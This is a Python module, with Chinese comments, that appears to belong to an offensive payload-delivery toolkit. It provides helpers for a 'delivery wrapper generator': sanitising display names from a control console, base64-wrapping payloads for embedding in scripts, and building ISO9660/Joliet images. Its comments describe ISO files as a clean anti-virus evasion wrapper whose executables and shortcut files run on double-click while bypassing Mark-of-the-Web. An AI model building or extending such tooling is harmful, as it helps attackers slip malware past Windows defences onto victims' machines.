# -*- coding: utf-8 -*-
"""投递外壳生成器公共工具（自 delivery.py 拆出，1.0.7）。"""
import base64
import os
import random
import shutil
import struct
import time
import zipfile

from .. import lnk as _lnk


_ICO_CACHE = {}


def _tag(n=8):
    return "".join(random.choice("0123456789abcdef") for _ in range(n))


def _safe_display(name):
    """清洗投递显示名，防止拼出 out_dir 之外的路径。

    deliver() 里 20 个生成器都是 `os.path.join(out_dir, display + ".xxx")`，
    display 直接来自控制台表单。不清洗的话 `../../x` 就能任意写文件
    （投递文件内容可控，等于任意内容写入原语）。Windows 上还会因为
    `:` / `*` / `?` 等字符直接抛 OSError。
    保留中文与常见可见字符，只替换路径分隔符与 Windows 非法字符。
    """
    s = str(name or "").strip()
    bad = '<>:"/\\|?*\x00-\x1f'
    out = []
    for ch in s:
        out.append("_" if ch in bad else ch)
    s = "".join(out)
    # 去掉所有 ..（避免任何形式的上级引用）
    while ".." in s:
        s = s.replace("..", ".")
    s = s.strip(" .")
    return (s[:80] or "文档_" + _tag(4))


def _write(path, data):
    os.makedirs(os.path.dirname(os.path.abspath(path)) or ".", exist_ok=True)
    mode = "wb" if isinstance(data, (bytes, bytearray)) else "w"
    kw = {} if mode == "wb" else {"encoding": "utf-8", "newline": "\r\n"}
    with open(path, mode, **kw) as fh:
        fh.write(data)
    return path


def _b64wrap(data, width=120):
    """把 base64 切成固定宽度，方便嵌进脚本字符串（避免超长单行）。"""
    s = base64.b64encode(data).decode("ascii")
    return "\n".join(s[i:i + width] for i in range(0, len(s), width))


# ================================================================ ISO9660 ==
# 说明：Windows 10 起资源管理器原生支持双击挂载 .iso（不需要装虚拟光驱）。
# 挂载后是只读盘符，里面的 exe 可以直接执行，lnk 的相对路径也能解析。
# 所以 ISO 是最干净的「免杀壳」之一：载荷在挂载后的文件系统里，
# 不经过 Mark-of-the-Web，也不需要解压目录。

_SECTOR = 2048


class _Node(object):
    __slots__ = ("name", "data", "children", "hidden", "lba", "size",
                 "iso_name", "parent", "num", "jlba", "jsize")

    def __init__(self, name, data=None, children=None, hidden=False):
        self.name = name
        self.data = data
        self.children = children or []
        self.hidden = hidden
        self.lba = 0
        self.size = 0
        self.jlba = 0
        self.jsize = 0
        self.iso_name = b""
        self.parent = None
        self.num = 0

    @property
    def is_dir(self):
        return self.data is None


def _both16(v):
    return struct.pack("<H", v) + struct.pack(">H", v)


def _both32(v):
    return struct.pack("<I", v) + struct.pack(">I", v)


def _rec_time(ts=None):
    """7 字节目录记录时间戳。"""
    t = time.localtime(ts or time.time())
    off = -time.timezone // 900 if not time.daylight else -time.altzone // 900
    return bytes([max(0, min(255, t.tm_year - 1900)), t.tm_mon, t.tm_mday,
                  t.tm_hour, t.tm_min, t.tm_sec, off & 0xFF])


def _dir_rec(name_bytes, lba, size, flags):
    body = bytearray()
    body += b"\x00"                      # 扩展属性长度
    body += _both32(lba)
    body += _both32(size)
    body += _rec_time()
    body += bytes([flags, 0, 0])
    body += _both16(1)
    body += bytes([len(name_bytes)])
    body += name_bytes
    if (33 + len(name_bytes)) % 2:
        body += b"\x00"
    return bytes([len(body) + 1]) + bytes(body)


def _pt_rec(name_bytes, lba, parent, big):
    body = bytearray()
    body += bytes([len(name_bytes), 0])
    body += struct.pack(">I" if big else "<I", lba)
    body += struct.pack(">H" if big else "<H", parent)
    body += name_bytes
    if len(name_bytes) % 2:
        body += b"\x00"
    return bytes(body)


def _mangle(name, used):
    """ISO9660 Level 1 文件名：8.3 大写，重名加 ~N 后缀。

    中文名清洗后可能变成空串（ISO Level 1 只允许 A-Z 0-9 _），
    此时退化成 F<序号>，真正的显示名交给 Joliet 目录承载
    现代 Windows 挂载时优先读 Joliet，用户看到的仍是中文原名。
    """
    base, ext = os.path.splitext(name)
    clean = "".join(c for c in base.upper() if c.isalnum() and c.isascii() or c == "_")
    ext = "".join(c for c in ext[1:].upper() if c.isalnum() and c.isascii()) or ""
    stem = clean[:8]
    if not stem:
        stem = "F"
    cand = stem + ("." + ext[:3] if ext else "")
    n = 1
    while cand in used:
        suffix = "~%d" % n
        cand = stem[:8 - len(suffix)] + suffix + ("." + ext[:3] if ext else "")
        n += 1
    used.add(cand)
    return cand.encode("ascii")


def _joliet(name):
    return name.encode("utf-16-be")


def _collect(node, parent=None, acc=None):
    if acc is None:
        acc = []
    node.parent = parent
    acc.append(node)
    for c in node.children:
        _collect(c, node, acc)
    return acc


def _layout(node):
    """后序遍历给每个目录分配编号（父目录编号必须小于子目录）。"""
    counter = [1]

    def walk(n):
        if not n.is_dir:
            return
        n.num = counter[0]
        counter[0] += 1
        for c in sorted(n.children, key=lambda x: x.name.lower()):
            walk(c)

    walk(node)


def _dir_children(n):
    return sorted(n.children, key=lambda x: x.name.lower())


def _iso_dir_size(n):
    """目录的数据长度 = '.' + '..' + 每个子项，各自按 2048 对齐。"""
    total = 34 + 34
    for c in _dir_children(n):
        nm = c.iso_name
        total += 33 + len(nm) + (1 if (33 + len(nm)) % 2 else 0)
    return ((total + _SECTOR - 1) // _SECTOR) * _SECTOR


def _joliet_dir_size(n):
    total = 34 + 34
    for c in _dir_children(n):
        nm = _joliet(c.name)
        if len(nm) > 128:
            nm = nm[:128]
        total += 33 + len(nm) + (1 if (33 + len(nm)) % 2 else 0)
    return ((total + _SECTOR - 1) // _SECTOR) * _SECTOR


def _pad(b, sector=_SECTOR):
    r = len(b) % sector
    return b if r == 0 else b + b"\x00" * (sector - r)


def _pvd(vol_id, total_sectors, pt_size, pt_l, pt_m, root_rec, joliet=False):
    b = bytearray(_SECTOR)
    b[0] = 2 if joliet else 1
    b[1:6] = b"CD001"
    b[6] = 1
    b[8:40] = b" " * 32
    if joliet:
        vid = vol_id.encode("utf-16-be")[:32].ljust(32, b"\x00")
        b[40:72] = vid
        b[88:91] = b"%/E"                # Joliet Level 3 (UCS-2)
    else:
        b[40:72] = vol_id.upper().encode("ascii", "replace")[:32].ljust(32, b" ")
    b[80:88] = _both32(total_sectors)
    b[120:124] = _both16(1)
    b[124:128] = _both16(1)
    b[128:132] = _both16(_SECTOR)
    b[132:140] = _both32(pt_size)
    b[140:144] = struct.pack("<I", pt_l)
    b[148:152] = struct.pack(">I", pt_m)
    b[156:190] = root_rec
    b[190:318] = (b" " * 128) if not joliet else b"\x00" * 128
    b[318:446] = b" " * 128
    b[446:574] = b" " * 128
    b[574:702] = b" " * 128
    stamp = (time.strftime("%Y%m%d%H%M%S", time.gmtime()) + "00").encode("ascii") + b"\x00"
    b[813:830] = stamp
    b[830:847] = stamp
    b[847:864] = b"0" * 16 + b"\x00"
    b[864:881] = b"0" * 16 + b"\x00"
    b[881] = 1
    return bytes(b)
